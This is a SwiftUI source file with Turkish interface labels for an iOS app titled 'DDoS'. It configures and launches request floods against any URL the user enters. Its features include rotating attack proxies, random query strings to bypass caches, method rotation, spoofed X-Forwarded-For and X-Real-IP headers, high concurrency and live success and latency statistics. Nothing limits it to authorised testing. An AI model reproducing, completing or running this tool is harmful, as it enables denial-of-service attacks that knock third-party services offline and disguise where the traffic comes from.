// Sources/Proxy/ProxDDoSView.swift
import SwiftUI

struct ProxDDoSView: View {
    @StateObject private var store = ProxyStore()
    @StateObject private var engine = DDoSEngine()

    @State private var target = "https://"
    @State private var method = "GET"
    @State private var profile: AttackProfile = .browser
    @State private var headersText = ""
    @State private var bodyText = ""
    @State private var concurrency: Double = 64
    @State private var duration: Double = 60
    @State private var randomizePath = true
    @State private var adaptive = true
    @State private var rateLimitOn = false
    @State private var rateLimitRPS: Double = 500
    @State private var autoStopOn = false
    @State private var autoStopFailures: Double = 100
    @State private var methodRotation = false
    @State private var headerRealism = true
    @State private var wordlistText = ""
    @State private var showProxy = false
    @State private var showHealth = false
    @State private var showLogs = false
    @State private var err: String?

    private let methods = ["GET", "POST", "PUT", "DELETE", "HEAD", "PATCH", "OPTIONS"]

    var body: some View {
        NavigationStack {
            Form {
                targetSection
                profileSection
                headerSection
                paramsSection
                advancedSection
                proxySection
                liveSection
                if showLogs { logSection }
                actionSection
            }
            .navigationTitle("DDoS")
            .toolbar {
                ToolbarItemGroup(placement: .topBarTrailing) {
                    Button { showHealth = true } label: {
                        Image(systemName: "chart.bar.xaxis")
                    }
                    Button {
                        showLogs.toggle(); engine.setPublishLogs(showLogs)
                    } label: {
                        Image(systemName: showLogs
                              ? "list.bullet.rectangle.fill"
                              : "list.bullet.rectangle")
                    }
                }
            }
            .sheet(isPresented: $showProxy) { ProxyEditorView(store: store) }
            .sheet(isPresented: $showHealth) { HealthView(store: store) }
            .alert("Hata", isPresented: Binding(get: { err != nil },
                                                set: { if !$0 { err = nil } })) {
                Button("Tamam", role: .cancel) {}
            } message: { Text(err ?? "") }
            .onAppear {
                engine.attach(store: store)
                engine.setPublishLogs(showLogs)
                if headersText.isEmpty { headersText = headersString(profile.headers()) }
            }
            .onDisappear { engine.setPublishLogs(false) }
            .onChange(of: profile) { _, newValue in
                if newValue != .custom { headersText = headersString(newValue.headers()) }
            }
        }
    }

    @ViewBuilder private var targetSection: some View {
        Section("Hedef") {
            TextField("https://ornek.com veya http://IP:port", text: $target)
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
                .keyboardType(.URL)
            Picker("Method", selection: $method) {
                ForEach(methods, id: \.self) { Text($0) }
            }
        }
    }

    @ViewBuilder private var profileSection: some View {
        Section("Profil") {
            Picker("Profil", selection: $profile) {
                ForEach(AttackProfile.allCases) { Text($0.rawValue).tag($0) }
            }
        }
    }

    @ViewBuilder private var headerSection: some View {
        Section("Header / Body") {
            TextEditor(text: $headersText)
                .frame(minHeight: 110)
                .font(.system(.footnote, design: .monospaced))
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
            TextEditor(text: $bodyText)
                .frame(minHeight: 60)
                .font(.system(.footnote, design: .monospaced))
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
            Text("Body yalnızca GET/HEAD dışı methodlarda gönderilir.")
                .font(.caption2).foregroundStyle(.secondary)
        }
    }

    @ViewBuilder private var paramsSection: some View {
        Section("Parametreler") {
            HStack { Text("Eşzamanlılık"); Spacer(); Text("\(Int(concurrency))").monospacedDigit() }
            Slider(value: $concurrency, in: 1...512, step: 1)
            HStack { Text("Süre"); Spacer(); Text("\(Int(duration)) sn").monospacedDigit() }
            Slider(value: $duration, in: 5...600, step: 5)
        }
    }

    @ViewBuilder private var advancedSection: some View {
        Section("Gelişmiş") {
            Toggle("Adaptif eşzamanlılık (AIMD)", isOn: $adaptive)
            Toggle("Cache bypass (rastgele query)", isOn: $randomizePath)
            Toggle("Method rotasyonu", isOn: $methodRotation)
            Toggle("Header realizmi (XFF/X-Real-IP)", isOn: $headerRealism)
            Toggle("Rate limit", isOn: $rateLimitOn)
            if rateLimitOn {
                HStack { Text("RPS"); Spacer(); Text("\(Int(rateLimitRPS))").monospacedDigit() }
                Slider(value: $rateLimitRPS, in: 10...10000, step: 10)
            }
            Toggle("Auto-stop (ardışık hata)", isOn: $autoStopOn)
            if autoStopOn {
                HStack { Text("Eşik"); Spacer(); Text("\(Int(autoStopFailures))").monospacedDigit() }
                Slider(value: $autoStopFailures, in: 10...2000, step: 10)
            }
            VStack(alignment: .leading, spacing: 4) {
                Text("Path wordlist (satır satır, opsiyonel)").font(.caption)
                TextEditor(text: $wordlistText)
                    .frame(minHeight: 60)
                    .font(.system(.footnote, design: .monospaced))
                    .textInputAutocapitalization(.never)
                    .autocorrectionDisabled()
            }
        }
    }

    @ViewBuilder private var proxySection: some View {
        Section {
            Button { showProxy = true } label: {
                HStack {
                    Text("Proxy Havuzu")
                    Spacer()
                    Text(proxySubtitle).foregroundStyle(.secondary)
                }
            }
        }
    }

    private var proxySubtitle: String {
        var parts = ["\(store.count) adet"]
        if store.cooldownCount > 0 { parts.append("\(store.cooldownCount) soğumada") }
        return parts.joined(separator: " · ")
    }

    @ViewBuilder private var liveSection: some View {
        Section("Canlı") {
            row("Gönderilen", "\(engine.stats.sent)")
            row("Başarılı", "\(engine.stats.success)")
            row("Başarısız", "\(engine.stats.failed)")
            row("Bayt", ByteCountFormatter.string(fromByteCount: Int64(engine.stats.bytes),
                                                  countStyle: .binary))
            row("RPS", String(format: "%.1f", engine.stats.rps))
            row("Eşzamanlılık", "\(engine.stats.currentConcurrency)")
            row("p50 / p95 / p99",
                "\(engine.stats.p50) / \(engine.stats.p95) / \(engine.stats.p99) ms")
            if !engine.errors.isEmpty {
                let list = engine.errors.map { "\($0.key.rawValue): \($0.value)" }
                    .sorted().joined(separator: "  ")
                Text(list).font(.caption2).foregroundStyle(.secondary)
            }
        }
    }

    @ViewBuilder private var logSection: some View {
        Section {
            if engine.logs.isEmpty {
                Text("Henüz kayıt yok.").font(.caption).foregroundStyle(.secondary)
            } else {
                ForEach(engine.logs.suffix(60).reversed()) { e in logRow(e) }
            }
            Button(role: .destructive) {
                engine.clearLogs()
            } label: { Text("Logları temizle").frame(maxWidth: .infinity) }
        } header: {
            HStack {
                Text("Log"); Spacer()
                Text("\(engine.logs.count)").font(.caption2).foregroundStyle(.secondary)
            }
        }
    }

    private func logRow(_ e: LogEntry) -> some View {
        HStack(alignment: .top, spacing: 8) {
            Circle().fill(e.error == nil ? Color.green : Color.red)
                .frame(width: 6, height: 6).padding(.top, 6)
            VStack(alignment: .leading, spacing: 2) {
                Text("\(e.method) \(e.path)")
                    .font(.system(.caption, design: .monospaced)).lineLimit(1)
                Text("\(e.proxy) · \(e.status) · \(e.ms)ms · \(e.bytes)B\(e.error.map { " · \($0)" } ?? "")")
                    .font(.system(.caption2, design: .monospaced))
                    .foregroundStyle(.secondary).lineLimit(1)
            }
        }
    }

    @ViewBuilder private var actionSection: some View {
        Section {
            Button(engine.running ? "Durdur" : "Başlat") {
                engine.running ? engine.stop() : start()
            }
            .frame(maxWidth: .infinity)
            .foregroundStyle(engine.running ? .red : .green)
        }
    }

    private func row(_ k: String, _ v: String) -> some View {
        HStack { Text(k); Spacer(); Text(v).monospacedDigit() }
    }

    private func start() {
        guard let comps = URLComponents(string: target.trimmingCharacters(in: .whitespaces)),
              let scheme = comps.scheme?.lowercased(),
              scheme == "http" || scheme == "https",
              let host = comps.host, !host.isEmpty,
              let url = comps.url else {
            err = "Geçerli http/https URL gir."; return
        }
        let rotate = methodRotation
            ? methods.filter { $0 != "GET" || method == "GET" } : []
        var opts = DDoSEngine.Options(
            url: url, method: method,
            headers: parseHeaders(headersText),
            body: bodyText.isEmpty ? nil : bodyText.data(using: .utf8),
            concurrency: Int(concurrency),
            duration: duration,
            randomizePath: randomizePath,
            adaptiveConcurrency: adaptive,
            rateLimitRPS: rateLimitOn ? rateLimitRPS : 0,
            autoStopAfterFailures: autoStopOn ? Int(autoStopFailures) : 0,
            rotateMethods: rotate,
            randomizeHeaderValues: headerRealism,
            pathWordlist: wordlistText.split(whereSeparator: { $0 == "\n" || $0 == "\r" })
                .map { String($0).trimmingCharacters(in: .whitespaces) }
                .filter { !$0.isEmpty })
        opts.method = method
        engine.start(options: opts)
    }

    private func headersString(_ h: [String: String]) -> String {
        h.map { "\($0.key): \($0.value)" }.sorted().joined(separator: "\n")
    }

    private func parseHeaders(_ text: String) -> [String: String] {
        var out: [String: String] = [:]
        for line in text.split(whereSeparator: { $0 == "\n" || $0 == "\r" }) {
            guard let c = line.firstIndex(of: ":") else { continue }
            let k = line[line.startIndex..<c].trimmingCharacters(in: .whitespaces)
            let v = line[line.index(after: c)...].trimmingCharacters(in: .whitespaces)
            if k.isEmpty { continue }
            if v.lowercased() == "auto" { continue }
            out[k] = v
        }
        return out
    }
}

struct ProxyEditorView: View {
    @ObservedObject var store: ProxyStore
    @Environment(\.dismiss) private var dismiss
    @State private var text = ""

    var body: some View {
        NavigationStack {
            VStack(spacing: 0) {
                TextEditor(text: $text)
                    .font(.system(.footnote, design: .monospaced))
                    .textInputAutocapitalization(.never)
                    .autocorrectionDisabled()
                    .padding(8)
                Divider()
                HStack {
                    Text("\(store.count) geçerli").font(.caption).foregroundStyle(.secondary)
                    Spacer()
                    Button("Temizle") { text = ""; store.clear() }.foregroundStyle(.red)
                    Button("Kaydet") {
                        store.rawText = text; store.reload(); dismiss()
                    }.buttonStyle(.borderedProminent)
                }.padding()
            }
            .navigationTitle("Proxy Listesi")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .cancellationAction) {
                    Button("Kapat") { dismiss() }
                }
            }
            .onAppear { text = store.rawText }
        }
    }
}

struct HealthView: View {
    @ObservedObject var store: ProxyStore
    @Environment(\.dismiss) private var dismiss

    var body: some View {
        NavigationStack {
            List {
                ForEach(store.healthList, id: \.0.id) { (p, h) in
                    VStack(alignment: .leading, spacing: 4) {
                        HStack {
                            Text(p.display).font(.system(.caption, design: .monospaced))
                                .lineLimit(1)
                            Spacer()
                            Text(String(format: "%.0f%%", h.okEWMA * 100))
                                .font(.caption).foregroundStyle(h.okEWMA > 0.5 ? .green : .red)
                        }
                        Text("deneme: \(h.attempts) · başarı: \(h.successes) · lat: \(Int(h.latEWMA))ms · skor: \(String(format: "%.2f", h.score))")
                            .font(.caption2).foregroundStyle(.secondary)
                        if h.cooldownUntil > Date() {
                            Text("soğumada").font(.caption2).foregroundStyle(.orange)
                        }
                    }
                }
            }
            .navigationTitle("Proxy Sağlık")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .cancellationAction) {
                    Button("Kapat") { dismiss() }
                }
                ToolbarItem(placement: .topBarTrailing) {
                    Button { store.refresh() } label: {
                        Image(systemName: "arrow.clockwise")
                    }
                }
            }
            .onAppear { store.refresh() }
        }
    }
}
